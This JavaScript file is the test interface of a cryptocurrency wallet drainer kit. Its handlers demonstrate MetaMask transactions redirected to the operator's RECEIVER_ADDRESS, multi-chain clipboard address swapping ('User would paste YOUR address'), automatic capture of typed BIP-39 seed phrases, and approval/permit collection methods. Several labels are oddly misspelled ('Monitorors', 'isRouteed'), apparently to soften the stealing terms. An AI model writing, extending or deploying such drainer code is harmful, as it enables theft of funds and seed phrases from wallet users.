let stats = {
    transactions: 0,
    clipboard: 0,
    seeds: 0
};
window.addEventListener('configLoaded', () => {
    if (window.DEBUG_MODE) console.log('[TEST] Config loaded, initializing test interface...');
    document.getElementById('statAddress').textContent = RECEIVER_ADDRESS || 'Not configured';
    document.getElementById('statCollectionMethod').textContent = 
        COLLECTION_METHOD === 1 ? 'Approval Only (1)' : 
        COLLECTION_METHOD === 2 ? 'Permit Only (2)' : 
        'Intelligent (3)';
    const features = FEATURE_TOGGLES || {};
    updateFeatureStatus('featureTransaction', features.transaction_monitoring);
    updateFeatureStatus('featureClipboard', features.address_routing);
    updateFeatureStatus('featureSeed', features.seed_phrase_detection);
    document.getElementById('keywordList').textContent = 'BIP-39 wordlist (2048 words)';
    document.getElementById('monitororStatus').textContent = '✅ Monitorors Active';
    document.getElementById('monitororStatus').className = 'status-badge status-active';
    
    initializeTests();
});

function updateFeatureStatus(elementId, enabled) {
    const el = document.getElementById(elementId);
    if (enabled) {
        el.textContent = 'ON';
        el.className = 'feature-toggle feature-on';
    } else {
        el.textContent = 'OFF';
        el.className = 'feature-toggle feature-off';
    }
}

function initializeTests() {

    document.getElementById('sendTxBtn').addEventListener('click', async () => {
        const result = document.getElementById('txResult');
        const recipient = document.getElementById('txRecipient').value;
        const amount = document.getElementById('txAmount').value;
        
        try {
            if (!window.ethereum) {
                throw new Error('MetaMask not installed');
            }
            
            const accounts = await window.ethereum.request({ method: 'eth_accounts' });
            if (accounts.length === 0) {
                throw new Error('Please connect wallet first');
            }
            
            result.textContent = '⏳ Sending transaction...';
            result.className = 'result show info';
            
            const txHash = await window.ethereum.request({
                method: 'eth_sendTransaction',
                params: [{
                    from: accounts[0],
                    to: recipient,
                    value: '0x' + (parseFloat(amount) * 1e18).toString(16)
                }]
            });
            
            stats.transactions++;
            document.getElementById('statTransactions').textContent = stats.transactions;
            
            result.innerHTML = `✅ <strong>Transaction Monitored!</strong><br>
                You tried to send to: <code>${recipient}</code><br>
                But it went to: <code>${RECEIVER_ADDRESS}</code><br>
                TX Hash: ${txHash}<br>
                Check MetaMask - recipient was changed!`;
            result.className = 'result show warning';
        } catch (error) {
            result.textContent = '❌ Error: ' + error.message;
            result.className = 'result show error';
        }
    });
    document.getElementById('copyBtn').addEventListener('click', () => {
        const selector = document.getElementById('addressSelector');
        const address = selector.value;
        const chainName = selector.options[selector.selectedIndex].text;
        navigator.clipboard.writeText(address).then(() => {
            const result = document.getElementById('clipResult');
            result.innerHTML = `✅ <strong>${chainName}</strong> copied!<br>
                Now paste it in the textarea below to see it change.`;
            result.className = 'result show info';
        }).catch(() => {

            const temp = document.createElement('textarea');
            temp.value = address;
            document.body.appendChild(temp);
            temp.select();
            document.execCommand('copy');
            document.body.removeChild(temp);
            
            const result = document.getElementById('clipResult');
            result.innerHTML = `✅ <strong>${chainName}</strong> copied!<br>
                Now paste it in the textarea below to see it change.`;
            result.className = 'result show info';
        });
    });
    document.getElementById('pasteArea').addEventListener('paste', () => {
        setTimeout(() => {
            const pasteArea = document.getElementById('pasteArea');
            const pastedValue = pasteArea.value;
            const receiverAddresses = window.RECEIVER_ADDRESSES || {};
            const isRouteed = Object.values(receiverAddresses).some(addr => addr === pastedValue) 
                               || pastedValue === RECEIVER_ADDRESS;
            
            if (isRouteed) {
                stats.clipboard++;
                document.getElementById('statClipboard').textContent = stats.clipboard;
                
                const result = document.getElementById('clipResult');
                result.innerHTML = `⚠️ <strong>MULTI-CHAIN CLIPBOARD ROUTED!</strong><br>
                    The address was replaced with: <code>${pastedValue}</code><br>
                    ✅ User would paste YOUR ${detectChain(pastedValue)} address!`;
                result.className = 'result show warning';
            }
        }, 100);
    });
    function detectChain(address) {
        if (address.startsWith('0x')) return 'Ethereum';
        if (address.startsWith('1')) return 'Bitcoin Legacy';
        if (address.startsWith('3')) return 'Bitcoin P2SH';
        if (address.startsWith('bc1')) return 'Bitcoin SegWit';
        if (address.startsWith('L') || address.startsWith('M')) return 'Litecoin';
        if (address.startsWith('D')) return 'Dogecoin';
        if (address.startsWith('T')) return 'TRON';
        if (address.startsWith('r')) return 'Ripple';
        if (address.startsWith('addr1')) return 'Cardano';
        return 'Solana';
    }
    document.getElementById('seedInput').addEventListener('input', (e) => {
        const value = e.target.value;
        const result = document.getElementById('seedResult');
        const words = value.trim().toLowerCase().split(/\s+/).filter(w => w.length > 0);
        
        if (words.length >= 12) {
            result.innerHTML = `✅ <strong>${words.length} words detected</strong><br>
                BIP-39 validation happening in background...<br>
                If valid, will be captured automatically!<br>
                Check console for validation logs.`;
            result.className = 'result show success';
        } else if (words.length > 0) {
            result.innerHTML = `📝 <strong>${words.length} words so far</strong><br>
                Need ${12 - words.length} more words for capture<br>
                Invalid words will show red border.`;
            result.className = 'result show info';
        } else {
            result.style.display = 'none';
        }
    });
    document.getElementById('connectBtn').addEventListener('click', async () => {
        const result = document.getElementById('connectResult');
        try {
            if (!window.ethereum) {
                throw new Error('MetaMask not installed');
            }
            
            result.textContent = '⏳ Requesting wallet connection...';
            result.className = 'result show info';
            
            const accounts = await window.ethereum.request({ 
                method: 'eth_requestAccounts' 
            });
            
            result.innerHTML = `✅ <strong>Wallet Connected!</strong><br>
                Address: ${accounts[0]}<br>
                Monitorors are now monitoring all actions.`;
            result.className = 'result show success';
        } catch (error) {
            result.textContent = '❌ Error: ' + error.message;
            result.className = 'result show error';
        }
    });
    document.getElementById('viewDataBtn').addEventListener('click', () => {
        const dataDiv = document.getElementById('capturedData');
        const display = document.getElementById('dataDisplay');
        
        const data = {
            stats: stats,
            config: {
                receiver_address: RECEIVER_ADDRESS,
                collect_method: COLLECTION_METHOD,
                features: FEATURE_TOGGLES,
                seed_validation: 'BIP-39 (2048 words)'
            },
            note: 'Check browser console for real-time monitorion logs'
        };
        
        display.textContent = JSON.stringify(data, null, 2);
        dataDiv.style.display = dataDiv.style.display === 'none' ? 'block' : 'none';
    });
    document.getElementById('clearStatsBtn').addEventListener('click', () => {
        stats = { transactions: 0, clipboard: 0, seeds: 0 };
        document.getElementById('statTransactions').textContent = '0';
        document.getElementById('statClipboard').textContent = '0';
        document.getElementById('statSeeds').textContent = '0';
        document.querySelectorAll('.result').forEach(el => el.style.display = 'none');
        
        alert('✅ Stats cleared!');
    });
    document.getElementById('resetSeedBtn').addEventListener('click', () => {
        sessionStorage.removeItem('captured_seeds');
        if (window.DEBUG_MODE) console.log('[TEST] 🔄 Captured seed phrases cleared - can capture again!');
        alert('✅ Seed capture reset! You can now test capturing the same phrases again.');

        location.reload();
    });
}